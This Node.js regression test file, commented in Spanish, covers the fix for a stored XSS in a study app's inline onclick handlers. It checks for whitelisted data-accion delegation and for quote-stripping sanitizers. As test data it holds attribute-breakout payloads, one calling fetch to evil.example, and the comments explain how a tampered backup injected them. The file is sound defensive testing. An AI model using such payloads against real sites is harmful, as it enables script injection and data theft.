'use strict';

// Regresión del XSS almacenado reportado en el plan de 2026-12-07.
//
// El tokenizer HTML decodifica las entidades dentro del valor de un atributo
// ANTES de compilar el manejador inline. Por eso esc() (que convierte ' en
// &#39;) NO protege un valor interpolado dentro de onclick="fn('...')": la
// comilla reaparece y rompe la cadena JS. Se reproduce con un backup .json
// manipulado cuya "materia" acaba en el atributo del chip de filtro.
//
// La app migró los 122 manejadores inline a delegación con data-accion, así
// que el dato viaja como atributo escapado y se interpreta con JSON.parse:
// nunca como código.

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');

const ROOT = path.resolve(__dirname, '..');
const leer = (...parts) => fs.readFileSync(path.join(ROOT, ...parts), 'utf8');

const ARCHIVOS_GENERADORES = ['app.js', 'study-plan.js'];

// Extrae los manejadores inline de un fuente y devuelve el cuerpo del atributo.
function manejadoresInline(fuente) {
  const encontrados = [];
  const patron = /on(?:click|change|input|keydown|submit)=(\\?"([^"\n]*?)\\?")/g;
  let m;
  while ((m = patron.exec(fuente)) !== null) {
    encontrados.push(m[2]);
  }
  return encontrados;
}

// Extrae el cuerpo completo de una funcion por nombre, equilibrando llaves.
function cuerpoFuncion(fuente, nombre) {
  const escaped = nombre.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
  const patron = new RegExp('(?:async\\s+)?function\\s+' + escaped + '\\s*\\(');
  const inicio = fuente.search(patron);
  if (inicio < 0) return '';
  const llave = fuente.indexOf('{', inicio);
  if (llave < 0) return '';
  let profundidad = 0;
  for (let i = llave; i < fuente.length; i++) {
    if (fuente[i] === '{') profundidad++;
    else if (fuente[i] === '}') {
      profundidad--;
      if (profundidad === 0) return fuente.slice(llave, i + 1);
    }
  }
  return fuente.slice(llave);
}

test('ningún manejador inline interpola un valor controlable por el usuario', () => {
  const reincidentes = [];
  for (const archivo of ARCHIVOS_GENERADORES) {
    const fuente = leer(archivo);
    manejadoresInline(fuente).forEach((cuerpo, indice) => {
      if (!cuerpo.includes('${')) return;
      // Solo se admiten interpolaciones de identificadores simples: un indice
      // o un contador. Cualquier texto o expression con punto o corchete queda
      // fuera porque podria llevar cadena de usuario.
      const interpolaciones = cuerpo.match(/\$\{[^}]*\}/g) || [];
      const todasSimples = interpolaciones.every((expr) => /^\$\{\s*[A-Za-z_$][\w$]*\s*\}$/.test(expr));
      if (!todasSimples) {
        reincidentes.push(archivo + ' handler #' + indice + ': ' + cuerpo);
      }
    });
  }
  assert.deepEqual(
    reincidentes,
    [],
    'un manejador inline interpola un valor que puede traer texto del usuario:\n' + reincidentes.join('\n')
  );
});

test('ningún archivo del cliente conserva manejadores inline', () => {
  for (const archivo of ['index.html', ...ARCHIVOS_GENERADORES]) {
    const fuente = leer(archivo);
    const manejadores = manejadoresInline(fuente);
    assert.deepEqual(
      manejadores,
      [],
      archivo + ' todavia usa manejadores inline: ' + manejadores.join(' | ')
    );
  }
});

test('el escapado de contexto JS no se apoya en esc() dentro de atributos inline', () => {
  for (const archivo of ARCHIVOS_GENERADORES) {
    const fuente = leer(archivo);
    assert.doesNotMatch(
      fuente,
      /onclick="[^"]*\$\{esc\(/,
      archivo + ' usa esc() dentro de un manejador inline: esc() escapa para HTML, no para una cadena JS'
    );
  }
});

test('el HTML generado para los chips de filtro usa data-attributes y no onclick', () => {
  const app = leer('app.js');
  const renderFiltros = cuerpoFuncion(app, 'renderFiltros');
  assert.ok(renderFiltros, 'no se encontró renderFiltros');
  assert.doesNotMatch(renderFiltros, /onclick=/, 'los chips no deben depender de onclick');
  assert.match(renderFiltros, /data-accion="setFiltro"/, 'los chips deben llevar data-accion');
  assert.match(renderFiltros, /serializaArgs\(\[c\.key\]\)/, 'la clave debe ir serializada como JSON, no interpolada');
});

test('la vista Escuchar no interpola la materia en un manejador inline', () => {
  const plan = leer('study-plan.js');
  const renderEscuchar = cuerpoFuncion(plan, 'renderEscuchar');
  assert.ok(renderEscuchar, 'no se encontró renderEscuchar');
  assert.doesNotMatch(renderEscuchar, /onclick=/, 'la vista Escuchar no debe depender de onclick');
  assert.match(renderEscuchar, /data-accion="prepararGrabacion"/, 'Grabar debe usar data-accion');
  assert.match(renderEscuchar, /serializaArgs\(\[h\.materia\]\)/, 'la materia debe ir serializada como JSON');
});

test('la materia de un backup importado no conserva caracteres de control ni comillas', () => {
  const app = leer('app.js');
  const normalizar = cuerpoFuncion(app, 'normalizarRegistro');
  assert.ok(normalizar, 'no se encontró normalizarRegistro');
  assert.match(normalizar, /materia/, 'normalizarRegistro debe tratar la materia');
  assert.match(
    normalizar,
    /saneaTexto/,
    'la materia debe pasar por un saneador de texto, no por str() sin más'
  );

  // Comprobación funcional del saneador: las comillas desaparecen.
  const vm = require('node:vm');
  const sanea = app.slice(app.indexOf('function saneaTextoMateria'));
  const fin = sanea.indexOf('\n}');
  const cuerpo = sanea.slice(0, fin + 2);
  const sandbox = { module: { exports: {} } };
  vm.runInNewContext(cuerpo + '\nmodule.exports = saneaTextoMateria;', sandbox);
  const fn = sandbox.module.exports;
  assert.equal(fn('Matemática', 40), 'Matemática');
  assert.equal(fn("x');fetch('https://evil.example');//", 40), 'x);fetch(https://evil.example);//');
  assert.ok(!fn('a\nb').includes('\n'), 'debe eliminar saltos de linea');
});

test('el dispatcher solo ejecuta acciones de la lista blanca', () => {
  const ui = leer('ui-actions.js');
  assert.match(ui, /const ACCIONES = new Set\(/, 'debe existir una lista blanca de acciones');
  assert.match(ui, /ACCIONES\.has\(nombre\)/, 'el dispatcher debe validar contra la lista blanca');
  const valida = ui.indexOf('ACCIONES.has(nombre)');
  const ejecuta = ui.indexOf('root[nombre]');
  assert.ok(valida >= 0 && ejecuta > valida, 'la validacion debe ocurrir antes de resolver la funcion');
});

test('el dispatcher pasa los argumentos como datos, no como código', () => {
  const ui = leer('ui-actions.js');
  assert.match(ui, /JSON\.parse\(/, 'los argumentos deben leerse con JSON.parse');
  assert.match(ui, /serializaArgs/, 'debe existir un serializador de argumentos');
  // El serializador escapa el valor para el atributo: ninguna comilla sobrevive
  // sin escapar, asi que el tokenizer HTML no puede romper la cadena.
  const sandbox = { module: { exports: {} } };
  const vm = require('node:vm');
  const cuerpo = ui.slice(ui.indexOf('const ESCAPES'), ui.indexOf('function leeArgs'));
  vm.runInNewContext(cuerpo + '\nmodule.exports = { escAttr, serializaArgs };', sandbox);
  const { escAttr, serializaArgs } = sandbox.module.exports;
  const peligroso = 'x\');fetch(1);//';
  const atributo = serializaArgs([peligroso]);
  assert.ok(!atributo.includes('"'), 'el atributo no debe contener comillas sin escapar');
  // El navegador decodifica las entidades y JSON.parse recupera el valor exacto.
  const decodificado = atributo
    .replace(/&amp;/g, '&').replace(/&lt;/g, '<').replace(/&gt;/g, '>')
    .replace(/&quot;/g, '"').replace(/&#39;/g, "'");
  assert.deepEqual(JSON.parse(decodificado), [peligroso]);
  assert.equal(escAttr('a"b'), 'a&quot;b');
});
